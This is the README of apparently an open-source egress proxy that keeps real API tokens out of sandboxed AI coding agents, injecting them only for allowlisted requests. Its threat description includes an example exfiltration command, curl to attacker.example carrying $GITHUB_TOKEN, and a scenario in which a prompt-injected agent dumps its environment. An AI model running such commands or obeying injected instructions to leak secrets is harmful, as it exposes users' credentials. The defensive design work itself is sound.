# agent-egress-proxy

### Default-Deny HTTP/HTTPS Egress Proxy with Host-Side Credential Injection for Sandboxed AI Agents

[![CI](https://github.com/mc493/agent-egress-proxy/actions/workflows/ci.yml/badge.svg)](https://github.com/mc493/agent-egress-proxy/actions)
[![Release](https://img.shields.io/github/v/tag/mc493/agent-egress-proxy?color=blue&label=Release)](https://github.com/mc493/agent-egress-proxy/releases)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![Python 3.10+](https://img.shields.io/badge/python-3.10+-blue.svg)](https://www.python.org/downloads/)
[![Zero-Trust Egress](https://img.shields.io/badge/Policy-Default--Deny-brightgreen.svg)](#security-invariants)
[![SSRF Protection](https://img.shields.io/badge/SSRF-Private%20%7C%20IMDS%20%7C%20CGNAT%20Blocked-orange.svg)](#security-invariants)
[![PRs Welcome](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)](CONTRIBUTING.md)

**`agent-egress-proxy`** prevents prompt-injected or compromised AI coding agents from exfiltrating API keys, personal access tokens, or internal network services.

Instead of placing real secrets (`GITHUB_TOKEN`, `OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, `AWS_SECRET_ACCESS_KEY`) inside an agent's environment, the host runs `agent-egress-proxy` outside the guest trust boundary and passes only **inert placeholder tokens** (`GITHUB_TOKEN=placeholder-github-token`) to the child process. When an outbound request matches a strict `(origin, method, path_prefix)` allowlist, the host proxy swaps the placeholder header for the real host secret in transit.

If prompt injection induces the agent to run `env`, read `/proc/self/environ`, or `curl https://attacker.example/dump?k=$GITHUB_TOKEN`, the guest possesses only a worthless placeholder string and non-allowlisted hosts are rejected at the `CONNECT` layer.

---

## Architecture

```mermaid
flowchart TD
    A["Sandboxed Agent Process"] --> B["Placeholder Env Only"]
    B --> C["Host agent-egress-proxy"]
    C --> D["IOC + Default-Deny Check"]
    D --> E["Deny 403 + Audit Log"]
    D --> F["SSRF + Traversal Check"]
    F --> G["Host Secret Injection"]
    G --> H["Upstream HTTPS (No 302 Follow)"]
```

### Trust-Boundary Separation

1. **Guest Environment Scrubbing (`build_sandbox_env`):** Strips common credential environment variables (plus custom `strip_env` keys), injects `HTTP_PROXY`/`HTTPS_PROXY` and ephemeral CA paths (`SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `NODE_EXTRA_CA_CERTS`), and exports only placeholder values declared in `guest_env`.
2. **Ephemeral Per-Session TLS Inspection CA:** Generates a fresh 2048-bit RSA root CA inside a mode-`0700` temporary directory on startup and mints leaf certificates on demand with a bounded LRU cache (`MAX_LEAF_CACHE = 256`).
3. **Rule-Scoped Secret Substitution:** Uses constant-time `hmac.compare_digest` (and prefix-aware substring replacement) to substitute real credentials strictly on matching `(origin, method, path_prefix)` rules.
4. **Secret-Redacted JSONL Audit Trail:** Records every `ALLOW`, `DENY`, `DENY_CONNECT`, `DENY_SSRF`, `DENY_IOC`, and `UPSTREAM_ERROR` decision while scrubbing raw secret values from URLs and error payloads.

---

## Quickstart

### Install

```bash
git clone https://github.com/mc493/agent-egress-proxy.git
cd agent-egress-proxy
python3 -m venv .venv
source .venv/bin/activate
pip install -e ".[dev]"
```

### Run a Sandboxed Command

1. Keep real credentials exclusively in the **host** shell:

```bash
export GITHUB_TOKEN="ghp_real_host_token_never_exposed_to_guest"
```

2. Execute an agent or subprocess wrapped by a read-only GitHub policy ([examples/policy.github-readonly.json](examples/policy.github-readonly.json)):

```bash
agent-egress-proxy \
  --policy examples/policy.github-readonly.json \
  --audit-log /tmp/egress_audit.jsonl \
  -- python3 -c 'import os, httpx; print("guest env:", os.environ["GITHUB_TOKEN"]); r = httpx.get("https://api.github.com/repos/mc493/agent-egress-proxy", headers={"Authorization": f"Bearer {os.environ[\"GITHUB_TOKEN\"]}"}); print("status:", r.status_code)'
```

Inside the child process:
- `os.environ["GITHUB_TOKEN"]` evaluates strictly to `placeholder-github-token`.
- `GET https://api.github.com/repos/...` succeeds with the host-injected `Authorization` header.
- `POST https://api.github.com/repos/...` returns `403 Forbidden` before touching upstream.
- `GET https://api.github.com/user` returns `403 Forbidden` (outside `/repos/`).
- `GET https://attacker.example/exfil` fails at TLS `CONNECT` with `403 Forbidden`.

### Run as a Persistent Host Proxy Daemon

```bash
agent-egress-proxy \
  --policy examples/policy.multi-provider.json \
  --ioc-file examples/ioc_denylist.example.json \
  --host 127.0.0.1 \
  --port 8690 \
  --audit-log /var/log/agent-egress-audit.jsonl
```

### Python Library API

```python
from agent_egress_proxy import AgentEgressProxy, EgressPolicy, build_sandbox_env

policy = EgressPolicy.from_file("examples/policy.github-readonly.json")
with AgentEgressProxy(policy=policy, audit_log_path="/tmp/egress.jsonl") as proxy:
    sandbox_env = build_sandbox_env(proxy.proxy_url, proxy.ca_cert_path, policy)
    # Pass sandbox_env to subprocess.run(...) or container launch tooling
```

---

## Policy Schema

```json
{
  "allow": [
    {
      "origin": "https://api.github.com",
      "methods": ["GET", "HEAD"],
      "path_prefixes": ["/repos/"],
      "credential": {
        "header": "Authorization",
        "placeholder": "Bearer placeholder-github-token",
        "secret_env": "GITHUB_TOKEN",
        "prefix": "Bearer "
      }
    }
  ],
  "guest_env": {
    "GITHUB_TOKEN": "placeholder-github-token"
  },
  "strip_env": [
    "INTERNAL_DEPLOY_KEY"
  ],
  "blocked_hosts": [],
  "blocked_url_prefixes": [],
  "blocked_user_agents": []
}
```

| Field | Required | Description |
| :--- | :---: | :--- |
| `allow` | Yes | List of explicit `(origin, methods, path_prefixes, credential)` allow rules. Everything else is denied. |
| `allow[].origin` | Yes | Exact `scheme://host[:port]` origin (default ports `:80` and `:443` normalized). |
| `allow[].methods` | No | Allowed HTTP verbs (defaults to `["GET"]`). |
| `allow[].path_prefixes` | No | Allowed URL path prefixes; use trailing slashes (e.g. `"/repos/"`) for strict subtree boundaries. |
| `allow[].credential` | No | Host-side header swap rule (`header`, `placeholder`, `secret_env`, optional `prefix`). |
| `guest_env` | No | Inert placeholder variables exported into wrapped sandboxed child environments. |
| `strip_env` | No | Additional host environment variable names stripped from child environments beyond built-in defaults. |
| `blocked_hosts` / `blocked_url_prefixes` / `blocked_user_agents` | No | Threat IOC denylist entries that override all `allow` rules. Can also be loaded from `--ioc-file` (fail-closed if missing or invalid JSON). |

---

## Security Invariants

| Threat Class | Mitigation Implemented |
| :--- | :--- |
| **Credential Theft via Prompt Injection** | Real tokens reside solely in the host proxy's `host_env`; guest processes never observe real secrets in environment variables or audit logs. |
| **302 / 307 Redirect Credential Bounce** | Upstream `httpx.Client` enforces `follow_redirects=False`; 3xx responses are returned raw to the client without forwarding injected headers to redirect targets. |
| **Path-Prefix Traversal Bypass** | Iterative percent-decoding (up to 3 passes) rejects `..`, `.`, `%2e%2e`, `%252e%252e`, backslashes, and null bytes before evaluating `path_prefixes`. |
| **SSRF & DNS Rebinding (v0.2.0)** | Resolves and validates **every** A/AAAA record via `resolve_public_host_ips()`, **failing closed** on DNS errors, empty answers, split-answer DNS, `localhost`/`*.localhost`/`*.local`/`*.internal`/`metadata.google.internal`, `127.0.0.0/8`, RFC 1918 (`10/8`, `172.16/12`, `/16`), `169.254.0.0/16` (IMDS), `100.64.0.0/10` (CGNAT), `0.0.0.0`, `::1`, scoped link-local (`%`), and IPv4-mapped IPv6 (`::ffff:127.0.0.1`). A thread-safe `SSRFPinnedNetworkBackend` dials the pre-validated IP directly at `connect_tcp()` (preserving TLS SNI/X.509 hostname verification) and unconditionally blocks Unix domain sockets. |
| **IOC Override & Fail-Closed Denylist** | Host, URL-prefix, and User-Agent IOC denylists execute before allow rules; an unreadable or malformed `--ioc-file` aborts startup with `ValueError`. |
| **Request Smuggling & Memory Exhaustion** | Rejects duplicate, negative, or malformed `Content-Length`, rejects `Transfer-Encoding: chunked` without explicit length (`411`), caps inbound request bodies at `10 MiB` (`413`), and streams upstream responses with a bounded `max_response_bytes` cap (`25 MiB` default, `--max-response-bytes`, `502` + `DENY_RESPONSE_TOO_LARGE` on declared or decompressed gzip-bomb overflow). |

### Deployment Model & Explicit Boundaries

- **Network-Namespace Enforcement:** Setting `HTTP_PROXY` / `HTTPS_PROXY` is cooperative unless the sandboxed workload has **no direct outbound route** (e.g. a container or microVM whose only egress path is the host proxy socket/port). Pair `agent-egress-proxy` with container network isolation (`--network none` + host UDS/bridge proxy, or firewall egress drop rules) for hard kernel enforcement.
- **Socket-Layer DNS-Rebinding Immunity (v0.2.0):** `SSRFPinnedNetworkBackend` eliminates the `TTL=0` DNS-rebinding TOCTOU window by pinning TCP `connect()` to the exact IP validated before dispatch (`max_keepalive_connections=0`), while `httpcore` performs TLS SNI and certificate verification against the original DNS hostname.
- **Minimal Trusted Computing Base:** Pure Python with only two runtime dependencies (`httpx` and `cryptography`) and a compact, single-module proxy core for straightforward security review.

---

## Verification

```bash
pytest
ruff check src tests
```

The test suite executes real local HTTPS MITM tunnels, plain HTTP proxy dispatch, 302 redirect traps, double-encoded path-traversal bypasses, SSRF sweeps across private/CGNAT/IMDS/IPv6-mapped addresses, fail-closed DNS and split-answer DNS checks, `TTL=0` DNS-rebinding IP-pinning & Unix-socket denial proofs, declared & gzip-bomb upstream response-size caps, IOC denylist fail-closed checks, `Content-Length` smuggling bounds, and end-to-end CLI child-process environment isolation.

---

## Related Agent Defense Stack

`agent-egress-proxy` is part of a composable family of minimal, auditable security primitives for autonomous AI agents:

| Layer | Repository | Scope |
| :--- | :--- | :--- |
| **Origin Incident Postmortem** | [`ai-agent-scunthorpe-cctv-leak`](https://github.com/mc493/ai-agent-scunthorpe-cctv-leak) | Real-world AppSec case study on lexical collisions, BOLA, and inverted agent authorization |
| **Inbound MCP Tool Gate** | [`mcp-temporal-guard`](https://github.com/mc493/mcp-temporal-guard) | Zero-dependency fail-closed policy loader, canonical path jail, SQLite FOTL temporal rules with proofs, and offline audit replay |
| **Outbound Egress Gate** | **`agent-egress-proxy`** *(this repo)* | Default-deny HTTP/HTTPS proxy, host-side secret injection, anti-302 bounce, and SSRF hardening |
| **Kernel Defense Toolkit** | [`kshield`](https://github.com/mc493/kshield) | Zero-downtime Linux kernel compensating controls and tamper-evident WORM audit attestation |

---

## License

Released under the [MIT License](LICENSE).
